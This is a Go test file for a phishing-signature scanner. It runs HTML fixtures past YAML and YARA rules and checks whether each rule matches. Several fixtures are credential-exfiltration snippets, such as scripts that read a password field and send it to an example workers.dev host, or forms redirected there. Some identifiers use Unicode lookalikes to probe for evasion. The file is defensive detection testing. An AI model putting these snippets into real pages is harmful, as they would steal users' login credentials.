package signatures

import (
	"path/filepath"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/yara"
)

func TestPageContext(t *testing.T) {
	s := loadRepoScanner(t)
	var engine *yara.Scanner
	if yara.Available() {
		var err error
		engine, err = yara.NewScanner(filepath.Join("..", "..", "configs"))
		if err != nil {
			t.Fatal(err)
		}
	}
	const (
		carrier  = "phishing_dhl_fedex"
		bank     = "phishing_bank_generic"
		workers  = "phishing_workers_dev_exfil"
		login    = `<form action="/login"><input type="password"></form>`
		tracking = `<title>DHL</title> Tracking number`
		remote   = `<script>fetch("https://api.example.org/products")</script>`
		cart     = `<script>fetch("https://api.example.workers.dev/cart",{method:"POST",body:cart})</script>`
		profile  = `<script>location.href="https://app.example.workers.dev/users/"+username</script>`
		item     = "<script>const item\u212aid = 'pass';</script>"
		setting  = "<span data-new\u017ftype='email'>Email</span>"
	)
	gap := strings.Repeat(" ", 5000)
	for _, tc := range []struct {
		name, rule, page string
		want             bool
	}{
		{"one carrier clue and a request", carrier, "DHL" + login + remote, false},
		{"different shipping forms", carrier, "<title>DHL</title>" + login + gap + "tracking number" + login, false},
		{"shipping clues near field", carrier, `<title>DHL</title><form action="/a">` + strings.Repeat(" ", 840) + `<input type="password"></form>` + strings.Repeat(" ", 840) + "tracking number", true},
		{"shipping clues far from field", carrier, tracking + strings.Repeat(" ", 850) + `<form action="/a">` + strings.Repeat(" ", 850) + `<input type="password"></form>`, false},
		{"different bank forms", bank, "online banking" + login + gap + "account number" + login, false},
		{"bank clues near field", bank, `<form action="/a">` + strings.Repeat(" ", 900) + `<input type="password"></form>` + strings.Repeat(" ", 1200) + "account number online banking", true},
		{"bank clues far from field", bank, "online banking account number" + strings.Repeat(" ", 1200) + `<form action="/a">` + strings.Repeat(" ", 900) + `<input type="password"></form>`, false},
		{"redirect without a field", workers, `<script>location.href="https://app.example.workers.dev/"+user.value</script>`, false},
		{"read before request", workers, `<form action="/login"><input type="email"><input type="password" id="p"></form><script>const item=p.value; fetch("https://api.example.workers.dev/"+item)</script>`, true},
		{"ordinary cart with login", workers, login + cart, true},
		{"cart with a longer identifier", workers, item + cart, false},
		{"cart with a longer identifier and a login", workers, item + login + cart, true},
		{"profile link beside a preference", workers, setting + profile, false},
		{"profile link beside an email field", workers, setting + `<input type="email">` + profile, true},
		{"transaction endpoint", workers, `<input type="password"><script>const transaction="https://api.example.workers.dev/order"</script>`, false},
		{"submit button destination", workers, `<form action="/login"><input type="password"><button formaction="https://api.example.workers.dev/login">Submit</button></form>`, true},
		{"form destination in variable", workers, login + `<script>const address="https://api.example.workers.dev/login";` + gap + `document.forms[0].action=address</script>`, true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := hasRule(s.ScanContent([]byte(tc.page), ".html"), tc.rule); got != tc.want {
				t.Errorf("YAML match = %t, want %t", got, tc.want)
			}
			if engine != nil {
				name := tc.rule
				if name == workers {
					name = "phishing_credential_exfil"
				}
				hits, err := engine.ScanBytesChecked([]byte(tc.page))
				if err != nil {
					t.Fatal(err)
				}
				found := false
				for _, hit := range hits {
					found = found || hit.RuleName == name
				}
				if found != tc.want {
					t.Errorf("YARA match = %t, want %t", found, tc.want)
				}
			}
		})
	}
}
